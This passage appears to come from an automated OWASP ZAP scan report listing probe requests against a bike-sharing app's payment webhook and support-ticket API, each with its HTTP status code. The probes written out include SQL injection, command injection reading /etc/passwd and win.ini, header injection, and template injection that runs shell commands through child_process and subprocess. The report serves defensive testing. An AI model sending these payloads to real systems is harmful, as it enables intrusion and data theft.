* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("Set-cookie: Tamper=9cd10b63-5b75-4325-99b6-91018d7d6fbc")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("URL='http://5642274606095224535.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"+response.write(943,401*722,368)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any?\nSet-cookie: Tamper=9cd10b63-5b75-4325-99b6-91018d7d6fbc")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any?\r\nSet-cookie: Tamper=9cd10b63-5b75-4325-99b6-91018d7d6fbc")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any?\r\nSet-cookie: Tamper=9cd10b63-5b75-4325-99b6-91018d7d6fbc\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any\nSet-cookie: Tamper=9cd10b63-5b75-4325-99b6-91018d7d6fbc")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any\r\nSet-cookie: Tamper=9cd10b63-5b75-4325-99b6-91018d7d6fbc")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("any\r\nSet-cookie: Tamper=9cd10b63-5b75-4325-99b6-91018d7d6fbc\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://\\5642274606095224535.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("https://5642274606095224535%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("https://5642274606095224535.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("https://5642274606095224535.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("https://\\5642274606095224535.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("pcGOwYxOhqiQEBaNCuCtXDdeYWlcYhjCQgRURBXqknKLCUJCZiumldgnhlODVsLQPXkbUAIyqOHJjiAbsWjOTTCtFxXTYXAtMRxDEyntBDRrdummQnVufYnpoqptAjMbjAgEHwgAvNillVrkAbFtpwCuCfbTeQlNSTXmkiHXhJOCaHdBhOIXoPcEelKLTsjMOIEbpghpUEGRMSnQlWOaKrZuqASJQqOaAXSSdfosBHndQCXkFMcPFSNkqqoYPBRNTgKfDVihtkSOwKZDvLuBFFwANclVaTJkpefnHRDgqGPwwlamgCwuDHnqMQKbxuLwkYOEkBmSMLTZdHKPgfIcAkoTNDHsWQbvanmGJWATsOUSmaMtcEGQmoHZaJoZLDlZNVLAhWSZgnQjlWDQpXrOgHTFopBqsjhodhxfYvRGVeYbkfGmxpiMKxRvmxDMLQvXgxlhXaQoCpWOqBrYRWSlnnTsTsxprgJcZbckYuSYDyQjLVyTPAUDQhQUMjOWmkf)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("response.write(943,401*722,368)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj 3322*6801 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj#set($x=9806*2851)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj#{8010*5171}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj${3860*5005}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj<%=5895*6116%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj<p th:text=\"${5071*3749}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{#1788*9839}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{2141*2566}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{@9020*7182}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{@math key=\"1367\" method=\"multiply\" operand=\"4723\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{{5678*5233}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{{62660|add:60240}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{{=7271*1761}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("zj{{print \"6062\" \"4434\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago%3Fquery=ZAP
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago (query)("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/mercadopago/
  * Node Name: `http://frontend/api/pagos/webhook/mercadopago/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/saludos
  * Node Name: `http://frontend/api/saludos ()({nombre})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/saludos/
  * Node Name: `http://frontend/api/saludos/ ()({nombre})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio/
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/fuera-servicio/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/cerrar-viaje
  * Node Name: `http://frontend/api/soporte/tickets/10/cerrar-viaje ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/cerrar-viaje
  * Node Name: `http://frontend/api/soporte/tickets/10/cerrar-viaje ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/cerrar-viaje/
  * Node Name: `http://frontend/api/soporte/tickets/10/cerrar-viaje/ ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/desbloquear
  * Node Name: `http://frontend/api/soporte/tickets/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/desbloquear
  * Node Name: `http://frontend/api/soporte/tickets/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/desbloquear/
  * Node Name: `http://frontend/api/soporte/tickets/10/desbloquear/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/confirmar
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/confirmar ()({referenciaPasarela,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/confirmar
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/confirmar ()({referenciaPasarela,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/confirmar/
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/confirmar/ ()({referenciaPasarela,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/anular
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/anular
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/anular/
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/anular/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/corregir
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/corregir ()({fechaFin,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/corregir
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/corregir ()({fechaFin,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/corregir/
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/corregir/ ()({fechaFin,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/suscripciones
  * Node Name: `http://frontend/api/suscripciones ()({membresiaId,cuponCodigo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/suscripciones
  * Node Name: `http://frontend/api/suscripciones ()({membresiaId,cuponCodigo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `409`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/
  * Node Name: `http://frontend/api/suscripciones/ ()({membresiaId,cuponCodigo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets
  * Node Name: `http://frontend/api/tickets ()({viajeId,categoria,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets
  * Node Name: `http://frontend/api/tickets ()({viajeId,categoria,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/
